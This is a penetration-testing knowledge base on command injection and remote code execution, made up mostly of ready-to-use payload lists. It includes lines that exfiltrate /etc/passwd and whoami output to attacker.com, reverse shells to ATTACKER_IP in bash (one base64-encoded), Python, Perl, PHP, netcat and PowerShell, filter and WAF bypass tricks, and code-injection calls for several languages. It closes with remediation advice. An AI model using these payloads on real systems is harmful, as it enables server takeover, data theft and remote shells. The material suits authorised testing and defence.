# Remote Code Execution (RCE) / Command Injection Knowledge Base

## Overview

Remote Code Execution (RCE) and OS Command Injection vulnerabilities allow an attacker to execute arbitrary operating system commands or code on the target server. Command injection occurs when user-supplied data is passed to a system shell without proper sanitization.

- **OWASP Classification**: A03:2021 - Injection
- **Common Targets**: Ping/traceroute utilities, file processing features, PDF generators, DNS lookup tools, any feature that interacts with OS commands
- **Severity**: Critical (CVSS 9.8)
- **Impact**: Full server compromise, data exfiltration, lateral movement, persistent backdoor installation

## Detection Methods

### Manual Testing

1. **Time-based detection**: Inject `; sleep 5` or `| timeout 5` and measure response delay
2. **Output-based detection**: Inject `; whoami` or `| id` and look for command output in response
3. **DNS-based (blind)**: Inject `` `nslookup attacker.com` `` and check DNS callback
4. **Error-based**: Inject invalid commands and look for shell error messages

### Common Injection Points

- URL parameters used in system commands
- File name parameters
- User-Agent, Referer, and other HTTP headers processed server-side
- Form fields that trigger server-side processing (email, filename, IP address)
- API parameters that interact with system utilities

### Automated Detection

```bash
# Commix - automated command injection tool
commix -u "http://target.com/ping?ip=127.0.0.1"

# Commix - POST data
commix -u "http://target.com/process" --data="host=127.0.0.1"

# Commix - with cookie
commix -u "http://target.com/ping?ip=127.0.0.1" --cookie="session=abc123"

# Nuclei - command injection templates
nuclei -u "http://target.com" -t command-injection/ -silent

# Manual with curl - time-based
curl -s -o /dev/null -w "%{time_total}" "http://target.com/ping?ip=127.0.0.1;sleep+5"
```

### Judgment Criteria

- Response time changes significantly with sleep/delay payloads
- System command output appears in HTTP response
- DNS/HTTP callback received from target server
- Error messages reveal shell type (bash, sh, cmd.exe, PowerShell)

## Exploitation Techniques

### Basic Command Injection Payloads

```bash
# Command separators (Linux)
; whoami
| whoami
|| whoami
& whoami
&& whoami
`whoami`
$(whoami)

# Command separators (Windows)
& whoami
| whoami
|| whoami
&& whoami

# Newline injection
%0awhoami
%0dwhoami
%0a%0dwhoami
```

### Blind Command Injection (Out-of-Band)

```bash
# DNS-based exfiltration
; nslookup $(whoami).attacker.com
; nslookup `whoami`.attacker.com
| nslookup %USERDOMAIN%.attacker.com   # Windows

# HTTP-based callback
; curl http://attacker.com/$(whoami)
; wget http://attacker.com/$(id|base64)
| curl http://attacker.com/?d=$(cat /etc/passwd|base64)

# DNS with data exfiltration
; x=$(cat /etc/passwd|base64|head -c 60); nslookup $x.attacker.com
```

### Blind Command Injection (Time-Based)

```bash
# Linux
; sleep 5
| sleep 5
`sleep 5`
$(sleep 5)

# Windows
& timeout 5
| ping -n 5 127.0.0.1
& ping -n 5 127.0.0.1

# Conditional time delay
; if [ $(whoami) = "root" ]; then sleep 5; fi
& if %USERNAME%==admin (timeout 5)
```

### Reverse Shell Payloads

```bash
# Bash reverse shell
; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Bash with base64 to avoid bad chars
; echo YmFzaCAtaSA+JiAvZGV2L3RjcC9BVFRBQ0tFUl9JUC80NDQ0IDA+JjE= | base64 -d | bash

# Python reverse shell
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Perl reverse shell
; perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in(4444,inet_aton("ATTACKER_IP")));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# PHP reverse shell
; php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Netcat reverse shell
; nc -e /bin/sh ATTACKER_IP 4444
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f

# PowerShell reverse shell (Windows)
& powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII.GetBytes($r)),0,$r.Length)}"
```

### Filter/WAF Bypass Techniques

```bash
# Space bypass
;{whoami}
${IFS}whoami
;whoami%09    # tab character
;cat</etc/passwd
;cat$IFS/etc/passwd
X=$'cat\x20/etc/passwd'&&$X

# Keyword bypass using variables
;a=who;b=ami;$a$b
;a=ca;b=t;$a$b /etc/passwd

# Keyword bypass using wildcards
;/bin/ca? /etc/pas?wd
;/???/??t /???/??ss??

# Using quotes to break keywords
;w'h'o'a'm'i
;w"h"o"a"m"i

# Using backslashes
;wh\oam\i
;c\at /et\c/pas\swd

# Base64 encoding
;echo d2hvYW1p | base64 -d | sh
;echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh

# Hex encoding
;echo 77686f616d69 | xxd -r -p | sh

# Using $() instead of backticks
;$(whoami)

# Double encoding
%253B%2520whoami

# Using environment variables
;echo ${PATH:0:1}   # outputs "/"
```

### Language-Specific Code Injection

```python
# Python eval/exec injection
__import__('os').system('whoami')
__import__('os').popen('id').read()
__import__('subprocess').check_output(['id'])

# Node.js
require('child_process').execSync('whoami').toString()

# PHP
system('whoami');
passthru('id');
shell_exec('whoami');
`whoami`

# Ruby
`whoami`
system('whoami')
exec('whoami')
%x(whoami)
```

## Verification Methods

1. **Confirm execution**: Verify command output in response or via callback
2. **Establish identity**: Run `whoami`, `id`, `hostname` to prove execution context
3. **Read proof file**: Read `/etc/hostname` or a unique file to prove server access
4. **Avoid damage**: Use read-only commands for verification, never destructive ones
5. **Evidence collection**:
   - Full HTTP request with payload
   - HTTP response showing command output
   - DNS/HTTP callback logs
   - Screenshots of reverse shell session

## Remediation Suggestions

### Quick Mitigations
- Implement WAF rules blocking command injection patterns
- Restrict outbound network connections from the server
- Run application with least privilege (non-root, restricted shell)
- Disable dangerous PHP functions: `system`, `exec`, `passthru`, `shell_exec`, `popen`

### Root Cause Fixes
- Avoid calling OS commands from application code entirely
- Use language-native libraries instead of shell commands (e.g., Python `ipaddress` instead of `ping`)
- If OS commands are necessary, use allowlists for permitted input values
- Use parameterized command execution (e.g., `subprocess.run(['ping', '-c', '1', user_input])` instead of `os.system('ping -c 1 ' + user_input)`)
- Implement strict input validation (alphanumeric only where applicable)
- Use sandboxed execution environments (containers, chroot)
